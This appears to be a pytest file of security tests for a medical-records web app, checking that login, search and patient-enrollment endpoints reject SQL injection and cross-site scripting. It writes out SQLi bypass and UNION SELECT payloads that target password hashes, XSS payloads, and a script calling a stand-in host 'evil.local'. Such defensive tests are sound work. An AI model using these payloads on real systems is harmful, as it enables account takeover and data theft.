import pytest
from app.database import query_db


def login_as(client, username, password):
    """Helper to authenticate test client."""
    return client.post('/auth/login', data={
        'username': username,
        'password': password
    }, follow_redirects=True)


def test_sqli_login_bypass_rejected(client, app):
    """
    SQL Injection Test (Authentication Bypass):
    Classic SQLi payloads in the login username field must fail authentication.
    """
    payloads = [
        "' OR '1'='1' --",
        "nadia.brennan' --",
        "' OR 1=1#",
        "admin' OR '1'='1"
    ]

    for payload in payloads:
        res = login_as(client, payload, "anything")
        assert res.status_code == 200
        assert b"Invalid username or password" in res.data
        assert b"Welcome back" not in res.data

    with app.app_context():
        log = query_db(
            "SELECT * FROM audit_logs WHERE action = 'LOGIN_FAILURE_UNKNOWN_USER' ORDER BY id DESC LIMIT 1",
            one=True
        )
        assert log is not None


def test_sqli_union_select_in_records_search(client):
    """
    SQL Injection Test (UNION-based Data Exfiltration):
    Attempting UNION SELECT in search bar must be treated as literal text.
    """
    login_as(client, 'liam.oconnor', 'OConnorPat99!@#')

    union_payload = "' UNION SELECT id, username, password_hash, email, role, full_name, '', '', '', '', '' FROM users --"
    res = client.get(f'/records/?q={union_payload}')
    assert res.status_code == 200
    assert b"No medical records found" in res.data
    assert b"$2b$" not in res.data
    assert b"AdminClinic" not in res.data


def test_sqli_in_admin_audit_search(client):
    """Verify parameterized query safety on admin audit-log filtering endpoints."""
    login_as(client, 'nadia.brennan', 'AdminClinic99!@#')

    res = client.get("/admin/audit-logs?q=' OR 1=1 --")
    assert res.status_code == 200
    assert b"No security audit logs match the specified criteria" in res.data


def test_reflected_xss_in_search_parameter(client):
    """Reflected XSS Test on GET search parameter."""
    login_as(client, 'liam.oconnor', 'OConnorPat99!@#')

    xss_payload = '<script>alert("XSS")</script><img src=x onerror=alert(1)>'
    res = client.get(f'/records/?q={xss_payload}')
    assert res.status_code == 200
    assert b'<script>alert("XSS")</script>' not in res.data
    assert b'<img src=x onerror=alert(1)>' not in res.data


def test_stored_xss_sanitized_on_patient_enrollment(client, app):
    """
    Stored XSS Test:
    Malicious HTML/JS injected into patient full_name during enrollment
    must be stripped before persistence in SQLite.
    """
    login_as(client, 'dr.mehta', 'MehtaDoc99!@#')

    res = client.post('/records/patients/create', data={
        'full_name': '<script>fetch("http://evil.local")</script>Alice Safe',
        'username': 'alice.safe',
        'email': 'alice.safe@mail.example'
    }, follow_redirects=True)

    assert res.status_code == 200
    assert b"Patient Account Provisioned" in res.data

    with app.app_context():
        user = query_db("SELECT full_name FROM users WHERE username = 'alice.safe'", one=True)
        assert user is not None
        assert "<script>" not in user['full_name']
        assert "Alice Safe" in user['full_name']
